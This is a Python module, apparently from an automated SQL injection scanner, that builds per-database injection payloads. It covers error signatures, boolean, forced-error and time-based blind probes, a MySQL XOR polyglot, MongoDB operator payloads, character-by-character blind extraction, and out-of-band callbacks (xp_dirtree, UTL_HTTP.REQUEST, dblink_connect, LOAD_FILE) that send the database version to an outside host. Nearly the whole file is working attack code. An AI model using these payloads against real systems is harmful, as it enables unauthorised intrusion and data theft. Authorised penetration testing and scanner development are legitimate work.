"""Per-DBMS detection primitives (Phase 2).

All payload strings come from the hunt-sqli skill's Payload & Detection
Patterns section. They are placed at the injection point as the raw value;
escaping for the position happens in render.py.
"""
from __future__ import annotations

import re

RELATIONAL = ["mysql", "postgresql", "mssql", "oracle", "sqlite"]

DEFAULT_DBMS_ORDER = [
    "mysql", "postgresql", "mssql", "oracle", "sqlite",
    "mongodb", "bigquery", "snowflake", "redshift",
]

# --- error signature matching -------------------------------------------------

ERROR_SIGNATURES: list[tuple[str, re.Pattern]] = [
    ("mysql", re.compile(r"check the manual that corresponds to your (mysql|mariadb) server version", re.I)),
    ("mysql", re.compile(r"you have an error in your sql syntax", re.I)),
    ("mysql", re.compile(r"unknown column '[^']+' in 'field list'", re.I)),
    ("mysql", re.compile(r"mysqlsyntaxerrorexception", re.I)),
    ("mysql", re.compile(r"warning.{0,20}\Wmysqli?_", re.I)),
    ("postgresql", re.compile(r"pg::syntaxerror", re.I)),
    ("postgresql", re.compile(r"error:\s+syntax error at or near", re.I)),
    ("postgresql", re.compile(r"psqlexception", re.I)),
    ("postgresql", re.compile(r"postgresql.{0,60}error", re.I)),
    ("mssql", re.compile(r"microsoft sql server", re.I)),
    ("mssql", re.compile(r"system\.data\.sqlclient", re.I)),
    ("mssql", re.compile(r"unclosed quotation mark", re.I)),
    ("mssql", re.compile(r"\[sql server\]", re.I)),
    ("mssql", re.compile(r"sqlexception", re.I)),
    ("oracle", re.compile(r"ora-\d{5}", re.I)),
    ("oracle", re.compile(r"quoted string not properly terminated", re.I)),
    ("oracle", re.compile(r"oracle.{0,20}driver", re.I)),
    ("oracle", re.compile(r"oracleexception", re.I)),
    ("sqlite", re.compile(r"sqlite error \d+", re.I)),
    ("sqlite", re.compile(r"sqlite3\.operationalerror", re.I)),
    ("sqlite", re.compile(r"\[sqlite_error\]", re.I)),
    ("sqlite", re.compile(r"sqlite3::exception", re.I)),
    ("mongodb", re.compile(r"mongoerror|mongoservererror|unknown operator|cast to objectid failed", re.I)),
    ("bigquery", re.compile(r"google bigquery|unclosed string literal", re.I)),
    ("snowflake", re.compile(r"snowflake.{0,30}(error|sql)", re.I)),
    ("redshift", re.compile(r"redshift.{0,30}error", re.I)),
]


def match_error_signatures(body: str) -> list[str]:
    """Return unique DBMS names matched, in signature order."""
    found: list[str] = []
    if not body:
        return found
    for dbms, rx in ERROR_SIGNATURES:
        if dbms in found:
            continue
        if rx.search(body):
            found.append(dbms)
    return found


# --- boolean-based blind ------------------------------------------------------

# Each predicate is TRUE on exactly one engine (hunt-sqli)
BOOLEAN_FINGERPRINTS: dict[str, str] = {
    "mysql": "'foo' 'bar' = 'foobar'",
    "mssql": "DATALENGTH('foo') = 3",
    "postgresql": "TO_HEX(1) = '1'",
    "oracle": "LENGTHB('foo') = '3'",
    "sqlite": "GLOB('foo*', 'foobar') = 1",
}


def boolean_payload(base: str, quote_char: str, cond: str, op: str = "AND") -> str:
    return f"{base}{quote_char} {op} {cond}-- -"


# --- forced-error oracle ------------------------------------------------------

FORCED_ERROR_TEMPLATES: dict[str, str] = {
    "mysql": "AND 1=(SELECT IF({cond},(SELECT table_name FROM information_schema.tables),1))",
    "postgresql": "AND 1=(SELECT CASE WHEN ({cond}) THEN CAST(1/0 AS INTEGER) ELSE 1 END)",
    "mssql": "AND 1=(SELECT CASE WHEN ({cond}) THEN 1/0 ELSE 1 END)",
    "oracle": "AND 1=(SELECT CASE WHEN ({cond}) THEN TO_CHAR(1/0) ELSE '1' END FROM dual)",
    "sqlite": "AND 1=(SELECT CASE WHEN ({cond}) THEN load_extension(1) ELSE 1 END)",
    "redshift": "AND 1=(SELECT CASE WHEN ({cond}) THEN CAST(1/0 AS INTEGER) ELSE 1 END)",
    "snowflake": "AND 1=(SELECT CASE WHEN ({cond}) THEN 1/0 ELSE 1 END)",
}


def forced_error_payload(dbms: str, base: str, quote_char: str, cond: str = "1=1") -> str | None:
    tmpl = FORCED_ERROR_TEMPLATES.get(dbms)
    if tmpl:
        return f"{base}{quote_char} {tmpl.format(cond=cond)}-- -"
    return cloud_dw_assert_payload(dbms, base, quote_char, truthy=(cond != "1=2"))


# --- cloud data warehouses (BigQuery / Snowflake / Redshift) ------------------

CLOUD_DW = ["bigquery", "snowflake", "redshift"]


def cloud_dw_assert_payload(dbms: str, base: str, quote_char: str,
                            truthy: bool) -> str | None:
    """hunt-sqli cloud-DW scripting oracle: IF TRUE THEN ASSERT FALSE -> 500,
    IF FALSE THEN ASSERT FALSE -> 200 (thin on UNION/SELECT blacklists)."""
    if dbms == "bigquery":
        cond = "TRUE" if truthy else "FALSE"
        return f"{base}{quote_char}; IF {cond} THEN ASSERT FALSE; END IF;"
    return None


# hunt-sqli cloud-DW constructs (Snowflake EXECUTE IMMEDIATE / SYSTEM$*,
# Redshift RAISE / pg_sleep, BigQuery RAISE read channel)
CLOUD_DW_PROBES: dict[str, list[str]] = {
    "bigquery": [
        "IF TRUE THEN ASSERT FALSE; END IF;",
        "RAISE USING MESSAGE = 'sqli-recon';",
    ],
    "snowflake": [
        "EXECUTE IMMEDIATE 'SELECT 1';",
        "SELECT SYSTEM$WAIT({n});",
        "RAISE USING MESSAGE = 'sqli-recon';",
    ],
    "redshift": [
        "RAISE USING MESSAGE = 'sqli-recon';",
        "SELECT pg_sleep({n});",
    ],
}


# --- NoSQL / MongoDB operators ------------------------------------------------

MONGODB_JSON_PAYLOADS = [
    '{"$ne": null}',
    '{"$gt": ""}',
    '{"$regex": ".*"}',
]
MONGODB_QUERY_OPERATORS = ["[$ne]=invalid", "[$regex]=.*"]


# --- time-based blind ---------------------------------------------------------

def time_payload(dbms: str, base: str, quote_char: str, n: int = 5,
                 op: str = "AND") -> str | None:
    if dbms == "mysql":
        return f"{base}{quote_char} {op} SLEEP({n})-- -"
    if dbms == "postgresql":
        return f"{base}{quote_char} {op} (SELECT 1 FROM (SELECT pg_sleep({n}))x)-- -"
    if dbms == "mssql":
        if op != "AND":
            return None
        return f"{base}{quote_char}; WAITFOR DELAY '0:0:{n}'-- -"
    if dbms == "oracle":
        return (f"{base}{quote_char} {op} 1=(SELECT CASE WHEN (1=1) THEN "
                f"DBMS_PIPE.RECEIVE_MESSAGE('a',{n}) ELSE 1 END FROM dual)-- -")
    if dbms == "sqlite":
        return (f"{base}{quote_char} {op} "
                f"(SELECT LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(300000000/2)))))==1-- -")
    if dbms == "redshift":
        if op != "AND":
            return None
        return f"{base}{quote_char}; SELECT pg_sleep({n})-- -"
    if dbms == "snowflake":
        if op != "AND":
            return None
        return f"{base}{quote_char}; SELECT SYSTEM$WAIT({n});--"
    if dbms == "bigquery":
        if op != "AND":
            return None
        # no sleep primitive in the skill — heavy computation via GENERATE_ARRAY
        return (f"{base}{quote_char}; SELECT COUNT(*) FROM "
                f"UNNEST(GENERATE_ARRAY(1, 50000000));--")
    return None


def time_payloads(dbms: str, base: str, quote_char: str, n: int = 5,
                  op: str = "AND") -> list[str]:
    """Primary time payload plus alternate syntactic forms for the same DBMS.

    Alternates are used as fallbacks when the primary payload is blocked.
    """
    out: list[str] = []
    p = time_payload(dbms, base, quote_char, n, op=op)
    if p:
        out.append(p)
    if op == "OR" and dbms in ("mssql", "redshift", "snowflake", "bigquery"):
        return out[:1]
    if dbms == "mysql":
        out.append(f"{base}{quote_char} {op} (SELECT 1 FROM (SELECT SLEEP({n}))x)-- -")
        out.append(f"{base}{quote_char} {op} SLEEP({n})=0-- -")
    elif dbms == "postgresql":
        if op == "AND":
            out.append(f"{base}{quote_char}; SELECT pg_sleep({n})-- -")
        out.append(f"{base}{quote_char} {op} 1=(SELECT 1 FROM pg_sleep({n}))-- -")
    elif dbms == "mssql":
        out.append(f"{base}{quote_char};WAITFOR DELAY '0:0:{n}'-- -")
        out.append(f"{base}{quote_char}; WAITFOR DELAY '00:00:{n:02d}'-- -")
    elif dbms == "oracle":
        out.append(f"{base}{quote_char} {op} 1=(SELECT 1 FROM "
                   f"(SELECT DBMS_SESSION.SLEEP({n}) FROM dual))-- -")
        out.append(f"{base}{quote_char} {op} 1=(SELECT 1 FROM "
                   f"(SELECT DBMS_LOCK.SLEEP({n}) FROM dual))-- -")
    elif dbms == "sqlite":
        out.append(f"{base}{quote_char} {op} "
                   f"(SELECT LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(150000000)))))=1-- -")
    elif dbms == "redshift":
        out.append(f"{base}{quote_char} {op} 1=(SELECT 1 FROM pg_sleep({n}))-- -")
    elif dbms == "snowflake":
        out.append(f"{base}{quote_char}; SELECT SYSTEM$WAIT({n}, 'SECONDS');--")
    elif dbms == "bigquery":
        out.append(f"{base}{quote_char}; SELECT COUNT(*) FROM "
                   f"UNNEST(GENERATE_ARRAY(1, 25000000));--")
    seen: set[str] = set()
    uniq: list[str] = []
    for x in out:
        if x and x not in seen:
            seen.add(x)
            uniq.append(x)
    return uniq


def mysql_xor_polyglot(n: int = 5) -> str:
    """XOR polyglot (hunt-sqli): single payload valid across quote contexts."""
    return ("if(now()=sysdate(),sleep({n}),0)/*'XOR(if(now()=sysdate(),sleep({n}),0))OR'"
            "\"XOR(if(now()=sysdate(),sleep({n}),0))OR\"*/").format(n=n)


# --- OOB callback payloads ----------------------------------------------------

def oob_payload(dbms: str, base: str, quote_char: str, host: str) -> str | None:
    if dbms == "mysql":
        return (f"{base}{quote_char} UNION SELECT LOAD_FILE(CONCAT('\\\\\\\\',"
                f"(SELECT @@version),'.{host}\\\\share'))-- -")
    if dbms == "mssql":
        return (f"{base}{quote_char}; DECLARE @q VARCHAR(1024); "
                f"SET @q='\\\\'+(SELECT @@version)+'.{host}\\x'; "
                f"EXEC master..xp_dirtree @q; --")
    if dbms == "postgresql":
        return f"{base}{quote_char}; SELECT dblink_connect('host={host} dbname=test'); --"
    if dbms == "oracle":
        return (f"{base}{quote_char} UNION SELECT UTL_HTTP.REQUEST("
                f"'http://{host}/sqli') FROM DUAL-- -")
    if dbms == "sqlite":
        return (f"{base}{quote_char} UNION SELECT "
                f"load_extension('\\\\{host}\\share\\evil');--")
    return None


# --- repair payloads (break-and-repair) ---------------------------------------

def repair_payloads(base: str, quote_char: str) -> list[str]:
    return [
        f"{base}{quote_char} {quote_char}",      # ' ' (MySQL adjacent literal)
        f"{base}{quote_char}||{quote_char}",     # '||' (PG/Oracle concat)
        f"{base}{quote_char}+{quote_char}",      # '+' (MSSQL concat)
        f"{base}{quote_char}-- -",               # comment the rest
        f"{base}{quote_char}#",                  # MySQL # comment
    ]


def quote_candidates(base: str) -> list[str]:
    """Quote chars to try, preferring bare (numeric context) when the value is digits."""
    out: list[str] = []
    if base.strip().isdigit():
        out.append("")
    out.extend(["'", '"'])
    return out


def condition_contexts(base: str) -> list[tuple[str, str]]:
    """(prefix, quote_char) contexts for value-position payloads.

    payload = prefix + quote_char + " AND <cond>-- -". Includes:
      - bare numeric context when the observed value is digits
      - single/double quote string contexts
      - LIKE wildcard close: LIKE '%<input>%' -> "<input>%'"
    """
    out: list[tuple[str, str]] = []
    if base.strip().isdigit():
        out.append((base, ""))
    out.append((base, "'"))
    out.append((base, '"'))
    out.append((base + "%", "'"))
    out.append((base + "%", '"'))
    # quote-free context for non-numeric values (expression / unquoted numeric slots)
    if not base.strip().isdigit():
        out.append((base, ""))
    # parenthesis-closing contexts (IN (...), (col = ...), nested conditions)
    out.append((base, ")"))
    out.append((base, "')"))
    out.append((base, '")'))
    return out


# --- identifier-context (sort / column / field) adapters ----------------------

IDENTIFIER_BOGUS = "nonexistent_xyz"
IDENTIFIER_CAST_PROBES = [
    "nonexistent_xyz::int",             # PostgreSQL cast
    "CAST(nonexistent_xyz AS SIGNED)",  # MySQL
    "CAST(nonexistent_xyz AS INT)",     # MSSQL
    "TO_NUMBER(nonexistent_xyz)",       # Oracle
]

IDENTIFIER_TIME_TEMPLATES = {
    "postgresql": "(select 1 from pg_sleep({n}))",
    "mysql": "(select sleep({n}))",
    "oracle": "(SELECT CASE WHEN (1=1) THEN DBMS_PIPE.RECEIVE_MESSAGE('a',{n}) ELSE 1 END FROM dual)",
    "mssql": "(SELECT 1); WAITFOR DELAY '0:0:{n}'--",
    "sqlite": "(SELECT LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(300000000/2)))))",
}


def identifier_time_payload(dbms: str, n: int = 5) -> str | None:
    tmpl = IDENTIFIER_TIME_TEMPLATES.get(dbms)
    return tmpl.format(n=n) if tmpl else None


# --- conditional time payloads (blind extraction, one truth condition) --------

TIME_COND_TEMPLATES: dict[str, str] = {
    "mysql": "{base}{q} AND IF(({cond}),SLEEP({n}),0)-- -",
    "postgresql": ("{base}{q} AND (SELECT CASE WHEN ({cond}) THEN "
                   "(SELECT 1 FROM (SELECT pg_sleep({n}))x) ELSE 1 END)-- -"),
    "mssql": "{base}{q}; IF ({cond}) WAITFOR DELAY '0:0:{n}'-- -",
    "oracle": ("{base}{q} AND 1=(SELECT CASE WHEN ({cond}) THEN "
               "DBMS_PIPE.RECEIVE_MESSAGE('a',{n}) ELSE 1 END FROM dual)-- -"),
    "sqlite": ("{base}{q} AND (SELECT CASE WHEN ({cond}) THEN "
               "(SELECT LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(300000000/2))))) ELSE 1 END)-- -"),
}


def time_cond_payload(dbms: str, base: str, quote_char: str, cond: str,
                      n: int = 5) -> str | None:
    tmpl = TIME_COND_TEMPLATES.get(dbms)
    if not tmpl:
        return None
    return tmpl.format(base=base, q=quote_char, cond=cond, n=n)


# --- blind extraction expressions ---------------------------------------------

BLIND_DB_EXPR = {
    "mysql": "SELECT database()",
    "postgresql": "SELECT current_database()",
    "mssql": "SELECT db_name()",
    "oracle": "SELECT user FROM dual",
    "sqlite": "SELECT sqlite_version()",
}


def blind_char_expr(dbms: str, expr: str, pos: int) -> str:
    """SQL expression returning the ASCII code of char `pos` (1-based)."""
    if dbms == "sqlite":
        return f"UNICODE(SUBSTR(({expr}),{pos},1))"
    if dbms == "oracle":
        return f"ASCII(SUBSTR(({expr}),{pos},1))"
    return f"ASCII(SUBSTRING(({expr}),{pos},1))"


def blind_len_expr(dbms: str, expr: str) -> str:
    if dbms == "mssql":
        return f"LEN(({expr}))"
    return f"LENGTH(({expr}))"
